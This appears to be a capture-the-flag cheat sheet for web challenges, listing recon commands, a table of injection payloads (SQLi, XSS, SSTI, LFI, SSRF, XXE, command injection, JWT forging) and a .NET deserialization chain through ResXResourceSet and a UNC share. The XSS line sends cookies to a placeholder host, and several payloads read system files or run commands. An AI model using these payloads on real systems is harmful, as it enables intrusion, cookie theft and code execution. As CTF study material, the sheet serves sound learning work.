# Web

Script skeleton: `rangekit/ctf/templates/web_session.py` (`BURP=1` sends it through Burp, `INSECURE=1` accepts a self-signed certificate).

## Recon

```bash
curl -si http://t/ | head -30             # headers: server, cookies, framework
curl -s http://t/robots.txt ; curl -s http://t/.git/HEAD ; curl -s http://t/sitemap.xml
ffuf -u http://t/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -mc 200,204,301,302,403
whatweb http://t/
```

Read the page source and every JS file (endpoints, keys, commented-out code). Source code given? Read it before fuzzing.

Run `curl -si` on **every** URL you come across in the first round (links, redirects, URLs in a history list or a log): a cookie, a header or an error page can hold the answer, and a browser hides it. Keep the full response in a file; do not keep only your summary of it.

## Vulnerability shortlist

| Sign | Try |
|---|---|
| `?id=`, search box | SQLi: `'`, `' OR 1=1-- -`, `sqlmap -u 'http://t/?id=1' --batch --dump` |
| reflected input | XSS: `<script>fetch('//YOUR/?c='+document.cookie)</script>`; check CSP |
| `{{7*7}}` shows `49` | SSTI (Jinja2): `{{cycler.__init__.__globals__.os.popen('id').read()}}` |
| file path / `?page=` | LFI: `../../../../etc/passwd`, `php://filter/convert.base64-encode/resource=index.php` |
| URL fetcher | SSRF: `http://127.0.0.1:<port>/`, `file:///etc/passwd`, cloud metadata `169.254.169.254` |
| ping / host field | command injection: `;id`, `$(id)`, `` `id` ``, `\|\|id` |
| file upload | `.php`, `.phtml`, double extension, `Content-Type` swap, polyglot image |
| XML input | XXE: `<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]>` |
| `pickle`, `unserialize`, `ObjectInputStream` | deserialization gadget |
| JWT | `alg: none`, weak secret (`hashcat -m 16500`), `kid` injection |
| Flask `session` cookie | `flask-unsign --decode --cookie '<c>'`, `--unsign --wordlist` |
| Node / JSON merge | prototype pollution: `{"__proto__": {"admin": true}}` |

## Tools

- Burp Suite: Proxy history, Repeater for every interesting request, Intruder for small fuzzing.
- `jwt_tool`, `flask-unsign`, `sqlmap`, `ffuf`.
- `katana -u http://t/ -jc -d 2 -silent`: crawl with `-jc`, which parses JavaScript and can reveal endpoints the HTML never links (it found a hidden `/api/` path in a local test).
- `jwt_tool` on a very new Python (3.14 on a current Kali) can die with `configparser.InvalidWriteError` when it writes its config. If you see it, run it from a venv with an older Python, or crack and forge with `pyjwt` and `hashcat -m 16500`. Not tested with every version.
- Windows `python` can be the Microsoft Store stub (exit code 49, runs nothing): run Python in Kali.
- A request bin for blind XSS/SSRF: webhook.site (online) or `python3 -m http.server` on a reachable host.

## .NET: the request names a class

Sign: a field such as `className` or `type` holds `Some.Namespace.Class`, on ASP.NET. Server code like this lets the client run `new <any type>(<my string>)`:

```csharp
Type t = Type.GetType(className, true);
object o = t.GetConstructor(new[] { typeof(string) }).Invoke(new object[] { message });
```

Find out what the server does with the name, one request at a time:

| Send | What it tells you |
|---|---|
| a class that does not exist | `TypeLoadException` with a stack trace: resolved by name, no allow list (the trace needs `customErrors` Off) |
| `System.Object` | `NullReferenceException` further down the handler: the type loaded, then something it lacks was used |
| `System.Version` + value `abc` | `ConstructorInfo.Invoke` above the handler frame: it calls a string constructor |
| `System.Uri, System, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089` + `http://a/b/../c` | `http://a/c` shown: the object's `ToString()` is the output |

- The offset after the handler frame (`+459`, `+623`) shows which step failed: compare it between inputs.
- Without an assembly name `Type.GetType` looks only in the calling assembly and `mscorlib`. Give the assembly-qualified name for everything else.
- `GetConstructor` also picks a constructor that takes `object` when no `string` one exists.

What to construct: do not stop at "which type returns file contents". Ask what each constructor does with the string while it runs: it can parse the file, and the path can be a UNC path to a share you control.

- `System.Resources.ResXResourceSet, System.Windows.Forms, ...` opens the named `.resx` and deserialises its `binary.base64` entries with `BinaryFormatter`: a `.resx` you control gives code execution.
- Payload: a `TypeConfuseDelegate` gadget (ysoserial.net). Build it on Windows with .NET Framework: the one built with Mono did not work.
- Check first that the target reaches port 445 outside: give it `\\portquiz.net\x` or your own host; a quick "network name is no longer available" error means the port was reached. `System.IO.StreamReader` + a UNC path then shows whether it can read your share.
- A public SMB share and any callback host are the user's to provide.

Observed on .NET Framework 4.8 under IIS. Other versions are not tested.
